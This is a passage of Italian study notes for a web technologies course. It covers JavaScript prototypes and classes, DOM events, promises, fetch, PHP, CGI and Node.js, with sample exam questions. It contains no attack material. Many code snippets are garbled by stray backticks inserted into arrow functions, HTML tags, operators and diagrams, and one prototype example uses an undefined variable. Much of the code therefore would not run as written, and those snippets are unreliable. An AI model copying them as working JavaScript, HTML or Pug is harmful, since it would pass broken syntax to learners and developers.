    return function(name) {
        console.log(`${message}${sep} ${name}!`);
    }
}
let helloGreeter = getGreeter("Hello"); // "cattura" message e sep
```

  - Domanda tipica: "Cos'è una closure e perché il loop `for` con `var` e con `let` si comporta diversamente nelle callback?" Motivazione: `let` crea un binding per iterazione, `var` condivide lo stesso binding.
- **Oggetti: copia** → assegnamento = stessa referenza; shallow copy (`{...obj}`, `Object.assign`) copia i valori ma le proprietà oggetto restano condivise; deep copy richiede ricorsione o `structuredClone`.
  - Domanda tipica: "Che differenza c'è tra assegnamento, shallow copy e deep copy; quando basta {...obj}?" Motivazione: la shallow copy condivide le proprietà oggetto annidate; il deep copy duplica ricorsivamente.
```javascript
function clone(object) {
    let copy = {};
    for (let key in object) {
        copy[key] = (typeof object[key] === "object") ? clone(object[key]) : object[key];
    }
    return copy;
}
```

- **Optional chaining `?.`** → interrompe la valutazione se l'intermedio è `null`/`undefined`, restituendo `undefined`; si combina con `??` per default.
  - Domanda tipica: "Cosa restituisce a?.b?.c se a è null e come si combina con ?? per un default?" Motivazione: ?. interrompe la catena su null/undefined restituendo undefined; ?? fornisce il default.
- **Strict mode** → `'use strict'`: errori su assegnazioni implicite a globali, `this` non coercito, nomi duplicati vietati.
```javascript
"use strict";
/* JavaScript code here */
```

- **`==` vs `===`** → `==` applica coercion (es. `'1'==1` true); `===` confronta tipo e valore. Preferire `===`.
- **Function expressions / dichiarazioni** → le dichiarazioni sono hoisted e chiamabili prima della definizione; le espressioni no.
```javascript
function greet(name, message = "Hello") {
    console.log(`${message} ${name}`);
}
```

```javascript
let greet = function(name) { console.log(`Hello ${name}!`); };
let salute = (name) =>` { console.log(`Howdy ${name}!`); };
```

- **Proprietà: flag e descriptor** → `writable`, `enumerable`, `configurable`; `Object.defineProperty` per controllarle.
- **Getter/setter** → `get prop()`/`set prop(v)` per logica di accesso/trascrizione dietro una proprietà.
```javascript
let p = {
    first: "John", last: "Smith",
    get fullName() { return `${this.first} ${this.last}`; },
    set fullName(name) { [this.first, this.last] = name.split(" "); }
};
p.fullName; // si accede come proprietà, senza ()
```

- **Scope** → globale, funzione, blocco; la catena di scope risolve i nomi dal più interno al più esterno.
- **Array: `length` e mutabilità** → `length` è proprietà scrivibile; `push/pop/shift/unshift` mutano; gli indici sono stringhe numeriche.
- **Metodi array** → `map/filter/reduce/find/some/every/forEach/slice/splice`; `map/filter/slice` non mutano, `splice` sì.
- **Iterazione** → `for...of` sugli iterabili, `for...in` sulle chiavi enumerable (da evitare sugli array).
- **Destructuring e rest** → `const {a, b} = obj`, `const [x, ...rest] = arr`; estrazione e splitto in un'unica espressione.

## Lezione 9 — Prototipi, Classi, Errori, Moduli

- **Ereditarietà prototipale** → ogni oggetto ha un prototipo (`[[Prototype]]`); la ricerca di proprietà sale la catena; `Object.getPrototypeOf`/`Object.setPrototypeOf` per ispezionarla/modificarla.
```js
let pet = { legs: 4 };
let cat = { name: "Garfield" };
Object.setPrototypeOf(cat, pet);
cat.legs;      // 4 (dalla catena)
snake.legs = 0; // snake ora ha una proprietà propria legs
```

  - Domanda tipica: "Descrivi la catena prototipale di `arr.push()` e cosa succede se manca una proprietà nella catena." Motivazione: è il meccanismo di delega alla base di metodi built-in e di `extends`.
- **`instanceof`** → verifica se il prototipo compare nella catena; funziona anche con classi.
  - Domanda tipica: "Come funziona instanceof e perché può fallire tra contesti (es. iframe) diversi?" Motivazione: cammina la catena prototipale confrontando per identità di riferimento; oggetti di realm diversi non condividono prototipi.
```js
pet instanceof Pet;    // true
pet instanceof Object; // true
```

- **Costruttori e `new`** → `new` crea oggetto, imposta `[[Prototype]]` al prototipo del costruttore, esegue il corpo con `this` = nuovo oggetto.
  - Domanda tipica: "Elenca i passi che esegue new Costruttore()." Motivazione: crea oggetto, imposta [[Prototype]] a Costruttore.prototype, esegue il corpo con this = nuovo oggetto, lo restituisce (se non restituisce altro).
- **`prototype` vs `[[Prototype]]`** → `F.prototype` è l'oggetto che `new F` metterà come prototipo; l'oggetto istanza usa `[[Prototype]]`. Distinzione spesso interrogata.
  - Domanda tipica: "Differenza tra F.prototype e obj.[[Prototype]]: chi li legge e quando?" Motivazione: F.prototype è il prototipo che new metterà agli oggetti; [[Prototype]] è il link reale di ogni oggetto nella catena.
```js
function Duck(name) { this.name = name; }
Duck.prototype = { eats: true };
let chuck = new Duck("Chuck");
chuck.eats; // true, via prototype
```

- **Classi ES6** → sugar sopra i prototipi; `constructor`, metodi, `static`, getter/setter; `extends` + `super()`.
  - Domanda tipica: "Cosa succede con extends e super() in termini prototipali, e dove finiscono i metodi di una classe?" Motivazione: extends imposta la catena prototipale; i metodi finiscono su Class.prototype, condivisi tra le istanze.
```js
class Pet {
    constructor(name) { this.name = name; }
    greet() { /* ... */ }
}
let pet = new Pet("Chuck");
```

```js
class Duck {
    species = "Duck";           // proprietà
    get fullDescription() { return `${this.name} the ${this.species}`; }
}
```

```js
class Duck extends Pet {
    greet() { console.log("Quack!"); } // override
}
```

- **Metodi su `this` vs prototype** → un metodo definito nel `constructor` è per istanza; uno su `Class.prototype` è condiviso.
```js
Pet.prototype.describe = describe; // metodo condiviso sul prototype
```

- **Array come oggetti** → sono oggetti con indici; `Array.isArray` per il test affidabile.
```js
let a = [1, 2, 3];
a[999] = 998;   // a.length diventa 1000
a.length = 3;   // tronca l'array
```

```js
let [a, b, ...rest] = [1, 2, 3, 4, 5]; // rest = [3, 4, 5]
```

```js
range[Symbol.iterator] = function() {
    return { current: this.min, max: this.max, step: this.step,
        next() {
            let n = { done: false, value: this.current };
            if (n.value >` this.max) n.done = true;
            this.current += this.step;
            return n;
        } };
};
```

- **Map vs Object** → Map accetta chiavi di qualsiasi tipo, mantiene l'ordine di inserimento, ha `size`; Object ha chiavi string/symbol e ordine meno garantito.
- **Set** → collezione di valori unici; `add/has/delete/size`; utile per deduplicare.
- **try/catch/finally** → `catch(err)` cattura; `finally` esegue sempre; `throw` solleva qualsiasi valore.
  - Domanda tipica: "Quando esegue finally e quali valori può lanciare throw?" Motivazione: finally esegue sempre, anche dopo un return; throw può sollevare qualsiasi valore, non solo Error.
```js
try {
    x = 1; // errore
} catch (error) {
    console.log(error.name, error.message);
} finally {
    console.log("done");
}
```

- **Errori custom** → estendere `Error` con `name`/`message` personalizzati; `throw new MiError(...)`.
```js
class MyError extends Error {
    constructor(message = "Whoops") { super(message); this.name = "MyError"; }
}
```

- **Moduli ES** → `export`/`import`; named vs default; tree-shaking; `import()` dinamico per lazy load.
  - Domanda tipica: "Differenza tra export named e default e quando conviene il import() dinamico?" Motivazione: i named permettono tree-shaking; il default è uno per modulo; import() carica a runtime per lazy load.
```js
// pet-module.js
export function Pet(name, age) { this.name = name; this.age = age; }
let msg = "Hello"; // privato, non esportato

// script-module.js
import { Pet, greet as greetPet } from './pet-module.js';
```


## Lezione 10 — JavaScript in a Browser Environment

- **Ambiti del browser** → `window` (globale, timer, location), DOM (albero degli elementi), BOM (navigator, screen, history, location).
```js
let msg = "Hello";
function greet(name) { console.log(`${msg}, ${name}!`); }

greet("Web Technologies");     // richiamata come funzione globale
window.greet("window object"); // la stessa funzione, come proprietà di window
```

- **Selezione: `querySelector(All)` vs `getElementsBy*`** → il primo accetta qualsiasi selettore CSS e restituisce array statico (All) o singolo nodo; `getElementsByClassName/TagName` restituiscono HTMLCollection live.
```js
document.getElementById("a");            // elemento per attributo id
document.getElementsByClassName("foo");  // HTMLCollection
document.getElementsByName("c");        // NodeList
document.querySelector("ul >` li");       // primo `< li>` che corrisponde
document.querySelectorAll("ul >` li");    // tutti i `< li>` che corrispondono
```

```js
let links = document.getElementsByTagName("a"); // HTMLCollection (1)
// ...il documento viene esteso con altri `< a>...
console.log(links); // HTMLCollection (3): la collezione si è aggiornata da sola
```

```js
let sidebar = document.querySelector(".sidebar");
let links = sidebar.querySelectorAll("a"); // cerca solo dentro sidebar
```

  - Domanda tipica: "Confronta `querySelectorAll` e `getElementsByClassName` in termini di selettori, tipo di ritorno e live vs static." Motivazione: la live collection si aggiorna da sola al mutate del DOM, l'array no.
- **`children` vs `childNodes`** → `children` solo elementi (Element); `childNodes` tutti i nodi inclusi text e comment; `firstElementChild` vs `firstChild`.
  - Domanda tipica: "Differenza tra children e childNodes e tra firstChild e firstElementChild?" Motivazione: childNodes include nodi text (gli spazi tra i tag) e comment; children solo elementi Element.
```html
<main><h1>Hello DOM!</h1><!-- comment --><p>DOM is `< em>FUN</em>!</p></main>
<script>
  document.querySelector("main").childNodes; // [#text, h1, #text, #comment, #text, p, #text]
  document.querySelector("main").children;   // HTMLCollection { h1, p }
</script>
```

- **Gerarchia classi dei nodi** → `EventTarget` → `Node` → `Document`/`Element`/`CharacterData`; `Element` ha metodi di selettura/creazione.
  - Domanda tipica: "Descrivi la gerarchia EventTarget → Node → Element e cosa aggiungono Document ed Element." Motivazione: EventTarget dà addEventListener; Node la traversata dell'albero; Element selettura/creazione; Document la root.
- **`nodeName` vs `tagName`** → su elementi `tagName` = tag in maiuscolo; su nodi text `nodeName` = `#text`; su document `#document`.
```js
let body = document.body;
body.firstChild.nodeName;         // "#text"
body.firstChild.tagName;          // undefined (non è un elemento)
body.childNodes[3].nodeName;      // "#comment"
body.firstElementChild.tagName;   // "H1"
```

- **Attributi come proprietà** → gli attributi HTML sono accessibili via `el.attr` (es. `el.id`) o `getAttribute/setAttribute`; le proprietà riflettono lo stato, gli attributi il markup.
```js
// `< input id="x" class="inp ok" name="field" custom="y">
let i = document.body.firstElementChild;
i.id;                     // "x", attributo standard
i.classList;               // DOMTokenList ["inp", "ok"]
i.custom;                  // undefined, non è un attributo standard
i.getAttribute("custom");  // "y"
```

```js
i.id = "w";
i.classList.remove("ok"); i.classList.add("err");
i.setAttribute("custom", "k");
i.removeAttribute("name");
// → `< input id="w" class="inp err" custom="k">
```

- **`innerHTML`/`outerHTML`** → `innerHTML` sostituisce il contenuto HTML (risk XSS se da input); `outerHTML` include l'elemento stesso.
```js
let h1 = document.querySelector("h1"); // `< h1 id="h">Hello `< em>DOM!</em></h1>
h1.innerHTML; // "Hello `< em>DOM!</em>"
h1.outerHTML; // "<h1 id=\"h\">Hello `< em>DOM!</em></h1>"

h1.innerHTML = "DOM: `< em>Wow!</em>";      // nuovo contenuto dell'elemento
h1.outerHTML = `<p>${h1.innerHTML}</p>`;  // l'<h1>` diventa un `< p>`  stesso contenuto
```

- **Metodi di inserimento DOM** → `appendChild`, `append`, `prepend`, `insertBefore`, `replaceChild`, `remove`; `cloneNode(deep)`.
```js
let heading = document.createElement("h1");  // nuovo `< h1>`  non ancora nel DOM
let title = document.createTextNode("Wow!"); // nuovo #text, non ancora nel DOM
heading.append(title);          // #text come figlio dell'<h1>
document.body.prepend(heading); // `< h1>` (con il suo figlio) in cima al `< body>
```

- **Dialoghi nativi** → `alert` (ok), `confirm` (booleano), `prompt` (stringa); bloccano il thread.
```js
alert("This page will ask for your input");
if (confirm("Do you want to continue?") === true) {
  let name = prompt("State your name:");
} else {
  console.log("user cancelled");
}
```

- **Bubbling e capturing** → la propagazione parte dal window, scende (capturing) e risale (bubbling); l'handler riceve l'evento in entrambe le fasi a seconda del terzo arg `true`.
```html
<section onclick="console.log('section');">
  `< article onclick="console.log('article');">
    `< p onclick="console.log('p');">Bubbling</p>
  `< /article>
</section>
<!-- output in console dopo un click su `< p>: p, article, section, document -->
```

  - Domanda tipica: "Descrivi le tre fasi di propagazione di un evento e l'effetto del terzo parametro di `addEventListener`." Motivazione: determina se l'handler si attiva in capturing o bubbling.
- **Delega degli eventi** → un solo handler sul genitore che filtra `event.target`; gestisce elementi aggiunti dinamicamente.
  - Domanda tipica: "Che cos'è la delega degli eventi e perché gestisce anche elementi aggiunti dinamicamente?" Motivazione: un handler sul genitore cattura per bubbling gli eventi dei figli, presenti o futuri.
```html
<table onclick="handler(event);"><!-- ...righe con celle `< td>... --></table>
<script>
  function handler(event){
    if (event.target.nodeName === "TD") {  // gestisce solo le celle
      let oldValue = parseInt(event.target.innerHTML);
      event.target.innerHTML = ++oldValue;
    }
  }
</script>
```

- **`this` negli handler e oggetto evento** → negli handler tradizionali `this` = elemento; l'oggetto evento porta `target`, `currentTarget`, `type`, `detail`.
  - Domanda tipica: "Negli handler tradizionali cosa vale this e qual è la differenza tra event.target ed event.currentTarget?" Motivazione: this = l'elemento a cui è legato l'handler (= currentTarget); target è l'elemento da cui l'evento è partito.
```html
<input type="button" value="Click me" onclick="handleClick();">
```

```js
input.onclick = () =>` console.log("Tap");     // sovrascrive l'handler da attributo
input.addEventListener("click", handleClick); // aggiunge una nuova funzione handler
```

```js
function handleClick(){ console.log(this.outerHTML); }
// assegnato all'<input>: stampa l'<input>`  assegnato al `< p>: stampa il `< p>
```

```js
function handler(event){ console.log(`You pressed ${event.key}`); }
document.querySelector("input").addEventListener("keyup", handler);
```

- **`stopPropagation` vs `preventDefault`** → il primo ferma la propagazione, il secondo il comportamento di default; `stopImmediatePropagation` ferma anche gli altri handler.
  - Domanda tipica: "Differenza tra stopPropagation, preventDefault e stopImmediatePropagation?" Motivazione: il primo ferma la propagazione, il secondo il comportamento di default, il terzo anche gli altri handler sullo stesso elemento.
```js
function handler(event){
  console.log(this.tagName);
  event.stopPropagation();
}
```

- **Dispatching e `isTrusted`** → `dispatchEvent` invia un evento sintetico; `isTrusted` distingue eventi reali da sintetiche.
  - Domanda tipica: "A cosa serve dispatchEvent e come fa isTrusted a distinguere eventi reali da sintetici?" Motivazione: dispatchEvent inietta eventi programmatici; isTrusted è true solo per eventi generati dal browser (es. click reale).
```js
let click = new Event("click");
input.dispatchEvent(click); // isTrusted === false per gli eventi generati via JS
```

- **Tabella eventi chiave** → click, dblclick, mouseover/out, keydown/up, input, change, submit, load, DOMContentLoaded.
- **`defer` vs `async`** → entrambi caricano in parallelo; `defer` esegue dopo il parsing in ordine, `async` appena pronto; senza attributi blocca il parsing.
  - Domanda tipica: "Confronta defer, async e script senza attributi in ordine di esecuzione e rispetto al parsing." Motivazione: senza attributi blocca il parsing; defer esegue dopo il parsing in ordine; async appena pronto, fuori ordine.
```js
document.addEventListener("DOMContentLoaded", () =>` {
  let h1 = document.body.querySelector("h1"); // ora il body esiste
  console.log(h1.innerHTML);
});
```

- **Single-threaded e sincronismo/asincronismo** → un solo thread di esecuzione; le operazioni bloccanti fermano tutto; l'asincronismo (timer, eventi, fetch) delega al browser.
  - Domanda tipica: "Perché il JS è single-threaded e come fa il browser a gestire asincronismo senza bloccare?" Motivazione: un solo thread di esecuzione; le operazioni asincrone (timer, eventi, fetch) sono delegate al browser e completate in coda.
- **Callback hell** → annidamento di callback che rende il codice illeggibile; risolto da Promise/async-await.
- **`XMLHttpRequest`** → API storica asincrona (`open/send/onload`); superseda da `fetch`.
- **Corpo della Response** → i metodi (`json/text/blob`) consumano il body una sola volta; per rileggerlo serve `clone()`.
- **IndexedDB** → database NoSQL nel browser per grandi quantità di dati strutturati, asincrono.

## Lezione 11 — Asincronismo e Rete

- **Asincronismo e event loop** → il motore esegue stack + code; le callback asincrone (timer, eventi, fetch) vengono accodate ed eseguite quando lo stack è vuoto.
```js
console.log("A");
setTimeout(() =>` { console.log("B"); }, 2000); // dopo 2000 ms
console.log("C"); // l'output è "A", "C" e infine "B"
```

```js
firstOperation(result, (r1) =>` {
  secondOperation(r1, (r2) =>` {
    thirdOperation(r2, (r3) =>` { console.log(r3); });
  });
});
```

- **Microtask vs task** → le microtask (promise, `queueMicrotask`) hanno priorità sui task (timer, eventi I/O).
- **Promise: ciclo di vita** → pending → fulfilled/rejected; irrevocabile; `then` registra callback, non le esegue subito.
>` ```mermaid
>` flowchart LR
>`   P["pending"] -->|resolve| F["fulfilled"]
>`   P -->|reject| R["rejected"]
>` ```

```mermaid
flowchart LR
  P["Codice produttore"] -->` PM["Promise"] -->` C["Codice consumatore"]
```

```js
let promise = new Promise(function(resolve, reject) {
  // executor: qui il codice produttore
});
```

```js
console.log(promise); // Promise { `< state>: "pending" }
```

  - Domanda tipica: "Descrivi il ciclo di vita di una Promise e cosa succede se chiami `then` dopo che è già risolta." Motivazione: le callback vengono eseguite comunque in coda (microtask), anche se la promise è già settle.
- **`then`/`catch`/`finally`** → `then` riceve il valore, `catch` il motivo, `finally` esegue sempre e non riceve valori; restituiscono sempre una nuova Promise.
  - Domanda tipica: "Cosa restituiscono then/catch/finally e perché finally non riceve il valore?" Motivazione: restituiscono sempre una nuova Promise (per il chaining); finally esegue sempre e ignora valore/motivo.
```js
promise.then(
  (result) =>` { /* Promise mantenuta */ },
  (error) =>` { /* Promise rifiutata */ }
);
```

```js
promise.catch((error) =>` { /* Promise rifiutata */ });
```

- **Chaining** → ogni `then` restituisce una promise; i valori restituiti "appiattiscono" la catena; le catene propagano gli errori fino al primo `catch`.
  - Domanda tipica: "Perché ogni then restituisce una nuova Promise e come viaggiano gli errori in una catena?" Motivazione: ogni gestore produce una promise col valore restituito; un throw equivale a reject e propaga fino al primo catch.
>` ```js
>` // con risultato originale 1: stampa 1, 1, 1
>` promise.then((r) =>` { console.log(r); return r * 2; });
>` promise.then((r) =>` { console.log(r); return r * 2; });
>` ```

>` ```mermaid
>` flowchart TD
>`   P["new Promise(executor)"] -->` T1[".then()"] -->` T2[".then()"] -->` T3[".then()"]
>` ```

```js
promise
  .then((r) =>` { console.log(r); return r * 2; }) // 1
  .then((r) =>` { console.log(r); return r * 2; }) // 2
  .then((r) =>` { console.log(r); return r * 2; }); // 4
```

- **Metodi statici** → `Promise.all` (tutte o reject al primo errore), `allSettled` (mai reject), `race` (prima che settle), `any` (prima che risolva), `resolve/reject`.
  - Domanda tipica: "Confronta Promise.all, allSettled, race e any in caso di reject." Motivazione: all rejecta al primo errore; allSettled non rejecta mai; race si ferma alla prima settle; any alla prima resolve.
```js
Promise.all([
  new Promise(res =>` setTimeout(() =>` res(3), 3000)),
  new Promise(res =>` setTimeout(() =>` res(2), 2000)),
  new Promise(res =>` setTimeout(() =>` res(1), 1000)),
]).then((result) =>` console.log(result)); // [3, 2, 1]
```

- **`async/await`** → sugar sulle Promise; `await` sospende la funzione async; restituisce sempre una Promise; errori gestiti con `try/catch`.
  - Domanda tipica: "Cosa succede a await dentro una funzione async e come si gestiscono i suoi errori?" Motivazione: await sospende la funzione fino al settle; la funzione restituisce sempre una Promise; gli errori si gestiscono con try/catch.
```js
async function g() {
  return 1; // equivale a restituire Promise.resolve(1)
}
```

```js
async function f() {
  let promise = new Promise((res) =>` setTimeout(() =>` res("Done"), 2000));
  let result = await promise; // l'esecuzione si mette in pausa qui
  return result;
}
```

- **`fetch`** → Promise verso la Response; opzioni method/headers/body; non rejecta su 404/500 (solo su error di rete) → controllare `response.ok`.
  - Domanda tipica: "Perché fetch non rejecta su 404/500 e come si verifica l'esito della richiesta?" Motivazione: reject solo su errori di rete; per gli errori HTTP controllare response.ok / status.
```js
let promise = fetch("url", [options]);
```

- **Response** → `ok`, `status`, `headers`, body methods (`json/text/blob`); consumo unico del body.
  - Domanda tipica: "Perché il body di una Response si consuma una sola volta e come si rilegge?" Motivazione: i metodi json/text/blob consumano il body; per rileggerlo serve clone() prima del consumo.
```js
let response = await fetch("./example.json");
console.log(response.headers.get('Content-Type'));
if (response.ok) { /* richiesta riuscita */ } else { /* errore */ }
```

```js
let response = await fetch("https://catfact.ninja/fact");
if (response.ok) {
  let fact = await response.json(); // corpo interpretato come JSON
}
```

- **Storage: cookie vs localStorage vs sessionStorage** → cookie inviati a ogni richiesta con scadenza e attributi (HttpOnly/Secure/SameSite); localStorage persistente per origin; sessionStorage per tab, svanisce alla chiusura.
  - Domanda tipica: "Confronta cookie, localStorage e sessionStorage per scadenza, scope e invio alle richieste." Motivazione: i cookie viaggiano a ogni richiesta con scadenza/attributi; localStorage persiste per origin; sessionStorage per tab.
```js
document.cookie = `name=${name}; max-age=10`; // scade dopo 10 secondi
```

- **AbortController** → `signal` per annullare fetch o listener; `abort()` scatena l'abort.
- **Serializzazione in fetch** → body come stringa/JSON/FormData; per JSON serve `JSON.stringify` + header `Content-Type`.
- **Gestione errori async** → `try/catch` attorno ad `await`; senza, un reject non gestito produce unhandled rejection.

## Lezione 12 — Web statico e dinamico, CGI, PHP

- **Web statico vs dinamico** → statico: file serviti identici a tutti (HTML/CSS/JS); dinamico: il server genera la risposta al volo (DB, sessioni, personalizzazione).
  - Domanda tipica: "Definisci web statico e dinamico e fai un esempio per ciascuno." Motivazione: statico = file identici per tutti; dinamico = risposta generata al volo (DB, sessioni, personalizzazione).
- **Limiti del web statico** → nessun contenuto per-utente, nessuna persistenza lato server, aggiornamenti richiedendo redeploy; motivano il server-side.
  - Domanda tipica: "Quali sono i limiti del web statico che motivano il server-side?" Motivazione: nessun contenuto per-utente, nessuna persistenza lato server, aggiornamenti con redeploy.
- **Linguaggi scripting server-side** → PHP, ASP, JSP: il server esegue il codice e restituisce HTML; il client vede solo markup.
  - Domanda tipica: "Come fa un linguaggio server-side come PHP a produrre HTML e cosa vede il client?" Motivazione: il server esegue il codice e restituisce HTML; il client vede solo markup, mai il sorgente.
- **CGI: meccanismo** → il server avvia un processo per richiesta; dati via stdin, risposta via stdout, parametri/ambiente via variabili d'ambiente (es. `QUERY_STRING`, `REQUEST_METHOD`).
  - Domanda tipica: "Descrivi come CGI passa dati e risposta tra server e script, e perché è costoso." Motivazione: un processo nuovo per ogni richiesta → overhead di fork/exec.
- **Limiti di CGI** → un processo per richiesta = lento ad alto traffico; nessuna riusabilità di stato; motivano fastCGI/PHP-FPM.
  - Domanda tipica: "Perché CGI è costoso ad alto traffico e cosa introducono fastCGI/PHP-FPM?" Motivazione: un processo per richiesta = overhead di fork/exec; i fast path riusano processi/worker.
- **PHP delimitatori** → codice tra `<?php ... ?>`; output fuori dai tag; `echo` per stampare.
  - Domanda tipica: "Dove va il codice PHP e come si stampa output?" Motivazione: codice tra `< ?php ... ?>`  tutto il resto è testo puro; echo per stampare.
```php
<title><?php echo "Hello PHP" ?></title>
<?php $array = ["Hello", "PHP"] ?>
<ul>
    `< ?php foreach($array as $item): ?>
        `< li><?= $item ?></li>
    `< ?php endforeach; ?>
</ul>
```

- **`$_GET` vs `$_POST`** → `$_GET` dai parametri URL (visibili, limitati, per letture); `$_POST` dal body (maggiore, per scritture/sensibili).
  - Domanda tipica: "Quando usare $_GET e quando $_POST, e perché GET è meno sicuro?" Motivazione: GET espone i dati nell'URL (log, cronologia, limited); POST nel body, per scritture/dati sensibili.
- **NGINX + PHP-FPM** → NGINX come reverse proxy/static server passa le richieste PHP a PHP-FPM che esegue lo script; separazione dei ruoli.
  - Domanda tipica: "Che ruolo hanno NGINX e PHP-FPM in uno stack e perché si separano?" Motivazione: NGINX serve i statici e fa da reverse proxy; PHP-FPM esegue gli script PHP; separazione dei ruoli e scalabilità.
- **Costo della duplicazione** → siti grandi generano versioni duplicate (~60M pagine, ~9TB nell'esempio) → motivano caching e CDN.
- **Richiamo Promise/fetch** → il lato client dinamico usa fetch/Promise per chiamare API senza reload.
```js
let promise = new Promise((resolve, reject) =>` {
    // l'executor chiama resolve(value) o reject(new Error(...))
});
promise.finally(() =>` { /* eseguita quando la promise si settle */ });
promise.then(
    (result) =>` { /* successo */ },
    (error) =>` { /* errore: error.message */ });
```

```js
async function f(){
    let response = await fetch("./example.json");
    response.headers.get('Content-Type');   // un singolo header
    for(let [key, value] of response.headers){ /* iterazione */ }
    let status = response.status;           // codice di stato
    if(response.ok){ /* richiesta riuscita */ }
    let fact = await response.json();       // corpo come JSON
}
```

- **Esempio CGI in shell** → script che legge `QUERY_STRING` e stampa header `Content-Type` + body.
```bash
#!/bin/bash
echo "Content-type: text/html; charset=utf-8"
echo ""
echo "<h1>Hello CGI!</h1>"
date +"%d/%m/%Y at %H:%M:%S"
```

## Lezione 13 — Node.js

- **Node.js = runtime JS multi-piattaforma event-driven**, costruito su V8 (Chrome) → esegue JS anche fuori dal browser.
  - Domanda tipica: "Cos'è Node.js e cosa lo distingue dal browser?" Schema: (1) Node = runtime open-source che esegue JS fuori dal browser, basato sul motore V8 di Chrome; (2) espone API proprie (fs, http, event loop) assenti nel browser; (3) motivazione: stesso linguaggio su client e server, I/O non bloccante; (4) limite: niente DOM, nessun window/document.
  - Node ≠ JS ≠ browser: browser = interprete JS in pagina; Node = interprete JS su OS con API proprie (fs, http).
- **Architettura single-thread + event loop** → ogni richiesta arriva in coda, viene processata, risultato scritto nella coda di risposta.
  - Confronto server multi-threaded (Apache/NGINX): ogni richiesta = thread proprio (bloccante, costo per request) → Node: 1 thread + coda eventi (non bloccante, I/O async).
  - Caso limite: CPU-bound pesante blocca l'event loop → niente computation intensa nel loop.
  - Domanda tipica: "Confronta un server multi-threaded (es. Apache) con Node.js." Schema: (1) multi-thread = 1 thread per richiesta, gestione bloccante, context-switch e memoria per thread; (2) Node = single-thread + event loop + non-blocking I/O, una richiesta non blocca le altre; (3) motivated: Node adatto a I/O-heavy (molte connessioni concurrenti, poche CPU), Apache a lavoro per-request pesante; (4) limite Node: task CPU-bound saturano il loop.
- **npm** → package manager di Node; gestisce dipendenze in `node_modules`.
  ```js
  import cowsay from 'cowsay';
  console.log(cowsay.think({ text: 'Hello Web Tech!' }));
  ```
- **package.json** → metadata + dipendenze + script del progetto; campi chiave: `main` (entry point), `type` (`commonjs`/`module`), `scripts`.
  - Domanda tipica: "A cosa serve package.json e quali campi sono essenziali?" Schema: (1) manifest del progetto Node: nome, versione, dipendenze (`dependencies`/`devDependencies`), script; (2) campi essenziali: `main` = entry point, `type` = modulo CommonJS o ESModule, `scripts` = comandi riutilizzabili (start/test); (3) motivated: rende il progetto riproducibile e avviabile con un solo comando (`npm start`); (4) caso limite: senza `main`/entry esplicito Node usa `index.js`.
  ```json
  {
    "name": "hello-web-technologies",
    "version": "0.0.1",
    "main": "app.js",
    "type": "module",
    "scripts": { "start": "node app.js" },
    "dependencies": { "cowsay": "^1.5.0" }
  }
  ```
- **node_modules** → cartella locale con tutte le dipendenze installate (annidata: dipendenze delle dipendenze).
  - Domanda tipica: "Perché node_modules è locale al progetto e non va su git?" Schema: (1) ogni progetto ha il proprio albero di dipendenze → isolation tra progetti; (2) non committato perché enorme e riproducibile da package.json + lockfile (`npm install`); (3) motivated: versioning riproducibile e repo leggero; (4) limite: senza lockfile le versioni transitive possono divergere.
- **http server in Node**: `http.createServer((req,res)=>...)` + `listen(port)` → request/response objects nativi, niente framework.
  ```js
  import http from 'http';
  const PORT = 3000;
  http.createServer(function(request, response) {
    response.writeHead(200, { 'Content-Type': 'text/html' });
    response.write('<!DOCTYPE html><html><body><h1>Hello Web Tech</h1></body></html>');
    response.end();
  }).listen(PORT);
  ```
- **Debug VS Code**: azioni = attach al processo, breakpoint, step over/into/out, watch, call stack.
- **nodemon** → riavvia automaticamente il server a ogni cambio file (sviluppo).

## Lezione 14 — Esercizi e progetto

- Lezione vuota di teoria: contiene solo (1) esercizi d'esame e (2) traccia progetto per l'a.a. 2026/2027. Nessun concetto da compressare.

## Lezione 15 — Web app con Node.js (Node puro)

- **Routing manuale con Node puro** → si scrivono a mano router per path/method; gestisci tu 404 (path sconosciuto) e 405 (metodo non consentito).
  ```js
  import http from 'http';
  const PORT = 3000;
  let server = http.createServer();
  server.listen(PORT);
  server.on('request', handleRequest);
  ```
  ```js
  function handleRequest(request, response) {
    switch (request.url) {
      case "/":
        renderHomepage(request, response);
        break;
      case "/todo":
        handleTodoListRequest(request, response);
        break;
      default:
        handleError(request, response, 404, "Web page not found");
    }
  }
  ```
  ```js
  switch (request.method) {
    case "GET":
      handleTodoListRequestGet(request, response);
      break;
    case "POST":
      handleTodoListRequestPost(request, response);
      break;
    default:
      handleError(request, response, 405, "Unsupported method");
  }
  ```
- **Static files** → leggi il file da disco e lo servi con il corretto `Content-Type` (estensione → MIME).
  ```js
  case "/css/bootstrap.css":
    fs.readFile('./static/css/bootstrap.css', function (err, data) {
      response.writeHead(200, {'Content-Type': 'text/css'});
      response.end(data, 'utf-8');
    });
    break;
  ```
- **Pug (template engine)** → HTML parametrico con `#{locals}`, `if`, `each`.
  - Composizione: `include` (innesta un template), `extends` + `block` (layout con slot sostituibili).
  ```js
  import pug from "pug";
  let html = pug.renderFile("./templates/basic_example.pug");
  ```
  ```text
  doctype html
  html(lang="en")
    head
      title Hello Pug!
    body
      h1(class="foo") First Pug template
      p This is our first Pug template!
  ```
  ```text
  //- index.pug
  doctype html
  html
    include partials/head.pug
    body
      h1 Hello Pug!
      include partials/footer.pug
  ```
  ```text
  //- base-layout.pug
  body
    block heading
      h1 Pug Inheritance
    block content
    block footer
      footer This is the default footer.
  ```
  ```text
  extends ./base-layout.pug
  block content
    p The actual content of the homepage.
  block footer
    footer This is a specialized footer.
  ```
  ```js
  let html = pug.renderFile("./locals.pug", {
    "product": { "name": "Samsung S24", "description": "Smartphone" }
  });
  ```
  ```text
  h1 #{product.name.toUpperCase()}
  p Description: #{product.description}
  ```
  ```text
  if !user
    a(href="/login") Please, authenticate yourself.
  else if user.isAdmin
    p At your command, #{user.name}
  else
    p Welcome back, #{user.name}
  ```
  ```text
  ul
    each item in items
      li #{item.name} - € #{item.price.toFixed(2)}
    else
      li No pizza is available at the moment!
  ```
- **Body parsing manuale** → il corpo arriva come stream: eventi `data` (chunk) e `end` (fine) su `stream.Readable`; poi decodifichi `application/x-www-form-urlencoded` con `decodeURIComponent` e `+`→spazio.
  - Caso limite: chunk multipli → accumuli in buffer fino a `end`.
  ```text
  form(action="/todo" method="POST")
    label(for="todo") To-do Item
    input(type="text" id="todo" name="todo" required)
    button(type="submit") Save To-do
  ```
  ```js
  function parseRequestBody(request) {
    return new Promise((resolve, reject) =>` {
      let body = [];
      request
        .on('data', chunk =>` { body.push(chunk); })
        .on('end', () =>` {
